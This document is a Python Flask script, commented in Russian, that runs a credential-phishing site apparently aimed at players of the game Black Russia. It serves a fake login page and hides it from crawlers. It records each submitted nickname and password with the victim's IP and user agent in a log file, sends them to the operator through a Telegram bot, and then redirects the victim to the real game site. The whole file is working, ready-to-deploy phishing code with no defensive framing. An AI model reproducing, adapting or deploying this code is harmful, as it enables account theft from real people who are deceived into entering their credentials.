from flask import Flask, render_template, request, jsonify
from datetime import datetime
import os, requests

app = Flask(__name__)

# берём из переменных окружения (зададим через fly secrets)
BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
CHAT_ID   = os.environ.get("CHAT_ID", "")
LOG       = "/tmp/creds.txt"

WHITELIST_IPS = set()   # сюда свои IP, если надо скрыть страницу от себя
BLOCK_UA = ("bot", "crawler", "spider", "google", "yandex")

def is_visible(ip, ua):
    if ip in WHITELIST_IPS: return False
    if any(b in ua.lower() for b in BLOCK_UA): return False
    return True

def send_telegram(text):
    if not BOT_TOKEN or not CHAT_ID:
        print("TG not configured")
        return
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": CHAT_ID, "text": text, "parse_mode": "HTML"},
            timeout=5,
        )
    except Exception as e:
        print("TG error:", e)

def log_creds(nick, password, ip, ua):
    line = f"[{datetime.now():%Y-%m-%d %H:%M:%S}] IP={ip} | NICK={nick} | PASS={password} | UA={ua}\n"
    with open(LOG, "a", encoding="utf-8") as f:
        f.write(line)
    print(line, end="")
    send_telegram(
        f"🎣 <b>Новый ввод</b>\n"
        f"👤 <b>Ник:</b> <code>{nick}</code>\n"
        f"🔑 <b>Пароль:</b> <code>{password}</code>\n"
        f"🌐 <b>IP:</b> <code>{ip}</code>\n"
        f"🖥 <b>UA:</b> {ua[:80]}\n"
        f"🕒 {datetime.now():%Y-%m-%d %H:%M:%S}"
    )

@app.route("/")
def index():
    ip = request.headers.get("Fly-Client-IP", request.remote_addr)
    ua = request.headers.get("User-Agent", "")
    if not is_visible(ip, ua):
        return render_template("blank.html")
    return render_template("index.html")

@app.route("/api/login", methods=["POST"])
def login():
    data = request.get_json(silent=True) or request.form
    nick = (data.get("nick") or "").strip()
    password = (data.get("password") or "").strip()
    if not nick or not password:
        return jsonify({"ok": False, "msg": "Заполните все поля"}), 400
    ip = request.headers.get("Fly-Client-IP", request.remote_addr)
    ua = request.headers.get("User-Agent", "")
    log_creds(nick, password, ip, ua)
    return jsonify({"ok": True, "redirect": "https://blackrussia.online/"})

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8080)